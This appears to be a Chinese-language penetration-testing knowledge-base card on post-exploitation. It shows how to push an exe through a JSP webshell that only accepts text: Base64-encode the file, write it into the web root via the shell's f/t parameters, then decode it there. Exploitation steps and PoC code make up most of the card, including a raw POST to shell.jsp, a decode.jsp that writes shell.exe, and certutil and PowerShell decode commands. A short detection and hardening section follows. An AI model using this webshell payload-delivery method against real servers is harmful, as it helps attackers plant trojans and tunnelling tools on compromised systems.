---
id: web-java-rce-jsp-shell-base64-binary-upload-decode
title: JSP 木马上传只收文本：exe 先 Base64 编码经 JSP 写文件点上传，再在网站目录解码还原二进制
type: scenario
domain: web
path: web/java/rce
technique: jsp-shell-base64-text-upload-binary-decode
tags:
- jsp
- webshell
- base64
- file-write
- file-transfer
- payload-delivery
- post-exploitation
- java
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-16'
verification:
  verified_by: V1316
  verified_at: '2026-12-16T00:11:35+08:00'
  notes: 已对照原文核对：原文仅述 JSP 上传只支持可见字符、exe 先 Base64 编码后经 JSP 上传点在网站目录解码；写文件小马代码 f/t 参数与截图一致；解码页为标注的示例代码，原文未给实现；未涉及版本区间。
url: /docs/web/java/rce/web-java-rce-jsp-shell-base64-binary-upload-decode/
draft: false
kb_aliases:
- JSP 上传 exe 失败
- jsp 上传只支持可见字符
- Base64 编码 exe 上传
- 大马上传不了二进制
- JSP 写文件点传 exe
- webshell Base64 传工具
---

## 一句话结论

拿到 JSP 大马后想在目标网站目录放 exe（内网代理、端口转发、木马等）时，若木马的文件上传功能经字符串参数收内容、直接传二进制会损坏，可先在本地把整个 exe Base64 编码成纯可见 ASCII 文本，再经 JSP 写文件点（或小马 `f`/`t` 一类参数写文件页）把该文本上传写入 Web 目录，最后在目标上解码（JSP `Base64.getDecoder().decode` / Windows `certutil -decode` / PowerShell `FromBase64String`）还原并释放原始 exe。

## 原理

- **“JSP 上传只支持可见字符”的实质**：很多 JSP 木马/小马的写文件逻辑形如 `new FileOutputStream(application.getRealPath("/") + request.getParameter("f")).write(request.getParameter("t").getBytes())`——内容从请求参数读出成 Java `String` 再 `getBytes()` 落盘。HTTP 参数经 URL/表单编码与容器字符集解码成字符串，再按页面/请求字符集编回字节，二进制里非 ASCII 字节会在往返中被重编码或替换，写出的 exe 必然损坏，所以“大马的上传功能”传不了二进制。
- **Base64 是纯可见 ASCII 的安全通道**：Base64 字母表只含 `A-Za-z0-9+/=`，无论经过 URL 编码、表单、Java String、日志都能无歧义往返；exe 整体 Base64 后变成约 4/3 倍长的可见文本，可以走同一条文本写文件通道。
- **为什么要放网站目录并在目标端解码**：解码需要可运行的载体（JSP 页、命令执行或 PowerShell）。把文本文件先写进可访问的 Web 目录（应用根），再经只做解码的 JSP 页或系统自带工具还原成 exe 即可直接执行；Web 目录通常也是当前 Web 进程可写、路径好推断的天然落点。
- **权限边界**：还原出的 exe 以 JSP 容器进程身份运行，不是提权；该手法解决的是把二进制工具送进目标，而不是获得更高权限。

## 触发条件

- 已拿到 JSP WebShell（命令执行/文件读写木马），或存在可利用的 JSP 写文件点，能向 Web 可写目录写文本文件。
- 木马的“上传”只经字符串参数收内容（如 `getParameter(...).getBytes()` 写入），直接传二进制会在字符集转换中损坏，且没有可用的 multipart 二进制上传点（或上传点被 WAF/大小限制阻断）。
- 攻击者可把 Base64 文本送达目标；Web 目录可被脚本访问，或有其它方式在目标上执行解码。
- 待落地 exe 体积可控（Base64 膨胀约 33%，注意参数/字段长度上限）。

## 利用步骤

1. 本地把 exe 编码成单行 Base64：`base64 -w0 tool.exe > tool.b64`（Windows 可用 `certutil -encode tool.exe tool.b64`）。
2. 把 `tool.b64` 全文经文本上传通道写入目标 Web 目录（例如小马写文件点 `f=tool.b64`、`t=<Base64 文本>`；或用大马的文件写/编辑功能）。
3. 在目标上解码还原：放一个只做解码的 JSP 页访问之，或借命令执行执行 `certutil -decode tool.b64 tool.exe` / `powershell [IO.File]::WriteAllBytes('tool.exe',[Convert]::FromBase64String([IO.File]::ReadAllText('tool.b64')))`。
4. 核对还原文件大小/哈希与本地一致后执行 `tool.exe`（端口转发、代理、内网工具等）。
5. 清理解码页与 `.b64` 文本文件。

## PoC

```bash
# 本地：Base64 编码 exe（-w0 输出单行无换行）
base64 -w0 shell.exe > shell.b64
```

```text
# 经 JSP 小马写文件点（f=文件名、t=内容）写入 Web 目录
POST /shell.jsp HTTP/1.1
Content-Type: application/x-www-form-urlencoded

f=shell.b64&t=<shell.b64 全文 URL 编码后的 Base64 文本>
```

```jsp
<%-- 解码页 decode.jsp：把 shell.b64 还原为同目录 shell.exe（示例，原文未给解码代码） --%>
<%@ page import="java.nio.file.*,java.util.Base64" %><%
byte[] data = Base64.getDecoder().decode(Files.readAllBytes(Paths.get(application.getRealPath("/"), "shell.b64")));
Files.write(Paths.get(application.getRealPath("/"), "shell.exe"), data);
out.println("ok " + data.length);
%>
```

```text
# Windows 目标有命令执行时的等效解码
certutil -decode shell.b64 shell.exe
```

## 变体与关联

- 变体：解码改用 Windows 自带 `certutil -decode`（无需 JSP 解码页），或 PowerShell `[Convert]::FromBase64String` 写回 exe。
- 变体：单次写大小受限时，把 Base64 文本分段多次写入/追加后再解码，思路同 [[pentest-c2-certutil-encode-chunked-upload-decode-tool-transfer]] 的分块编码传 exe。
- 关联：写文件小马（`f`/`t` 参数、`FileOutputStream.write(request.getParameter("t").getBytes())`）同样可用来先写大马源码文本再写本卡的 Base64 文本；写文件 stager 传内容的思路见 [[web-generic-file-upload-writer-stager-intruder-request-splitting]]。
- 关联：命令执行下用 Base64 写 JSP 的对称场景见 [[web-java-rce-windows-command-exec-certutil-base64-jsp-write-cmdline-truncation]]；SQL 通道下 Base64 投递 exe 见 [[pentest-c2-os-shell-echo-chunked-certutil-decode-payload-drop]]。
- 边界：木马若具备真正的 multipart 二进制上传则无需本技巧；Web 目录禁止执行新文件、解码页被杀/无权限时需换系统工具解码；参数长度受限时需分块。

## 检测与防御

- 检测：Web 目录下出现 `.b64`/`.txt` 等 Base64 文本文件与新增 `.exe`；访问解码类 JSP 页（含 `Base64`/`FileOutputStream` 关键字）；Web 进程派生 `certutil.exe`、新 exe 或 PowerShell `FromBase64String`；请求参数中出现超长 Base64 串（`[A-Za-z0-9+/=]{200,}`）。
- 修复：写文件/上传接口校验内容与扩展名白名单，限制只能写入专用目录，禁止向 Web 目录写入脚本与可执行文件；WAF 拦截长 Base64 参数。
- 加固：Web 可写目录只读或关闭执行；监控 WebShell 行为（写出可执行文件、访问解码页）；Web 服务账户最小权限并开启 Windows 进程/文件审计。
